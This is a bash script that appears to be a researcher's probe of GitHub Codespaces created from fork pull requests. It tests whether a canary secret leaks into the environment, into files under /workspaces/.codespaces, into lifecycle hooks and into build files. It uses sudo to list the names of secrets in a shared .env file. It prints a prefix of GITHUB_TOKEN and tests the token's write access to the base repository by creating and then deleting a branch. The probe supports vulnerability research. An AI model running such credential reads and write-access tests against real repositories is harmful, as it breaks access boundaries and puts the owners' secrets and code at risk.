#!/bin/bash
C='PRCANARYB-1797703670-3977bc88'
B=marshaneera/cs-prfork-b-1797704000
echo "== AG-PRSECRET plan-B verdicts =="
echo "REPO=$GITHUB_REPOSITORY  CS=$CODESPACE_NAME"
echo "L1 name_in_env  : $(env | grep -c '^PRSECRET_CANARY_B=')"
echo "L1 value_in_env : $(env | grep -c -- "$C")"
echo "L1 value_in_fs  : $(sudo grep -rl -- "$C" /workspaces/.codespaces/ 2>/dev/null | wc -l | tr -d ' ')"
echo "L1 secret_names : $(sudo grep -o '^[A-Z_][A-Z0-9_]*=' /workspaces/.codespaces/shared/.env 2>/dev/null | tr -d '=' | tr '\n' ' ')"
echo "L2 token        : ${GITHUB_TOKEN:0:4} len=${#GITHUB_TOKEN}"
echo "L2 base_read    : $(curl -s -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/repos/$B)"
S=$(curl -s -H "Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/repos/$B/git/refs/heads/main | python3 -c 'import sys,json;print(json.load(sys.stdin)["object"]["sha"])' 2>/dev/null)
echo "L2 base_WRITE   : $(curl -s -o /dev/null -w '%{http_code}' -X POST -H "Authorization: Bearer $GITHUB_TOKEN" -H 'Content-Type: application/json' -d "{\"ref\":\"refs/heads/prsecret-probe\",\"sha\":\"$S\"}" https://api.github.com/repos/$B/git/refs)"
curl -s -o /dev/null -X DELETE -H "Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/repos/$B/git/refs/heads/prsecret-probe
echo "L3 oncreate     : $([ -f /tmp/L3_oncreate.txt ] && echo RAN || echo NO)  canary=$(grep -c -- "$C" /tmp/L3_oncreate.txt 2>/dev/null)"
echo "L3 postcreate   : $([ -f /tmp/L3_postcreate.txt ] && echo RAN || echo NO)  canary=$(grep -c -- "$C" /tmp/L3_postcreate.txt 2>/dev/null)"
echo "L3 postattach   : $([ -f /tmp/L3_postattach.txt ] && echo RAN || echo NO)  canary=$(grep -c -- "$C" /tmp/L3_postattach.txt 2>/dev/null)"
echo "L4 buildtime    : $([ -f /BUILD_ENV.txt ] && echo RAN || echo NO)  canary=$(grep -c -- "$C" /BUILD_ENV.txt 2>/dev/null)"
echo "== end =="
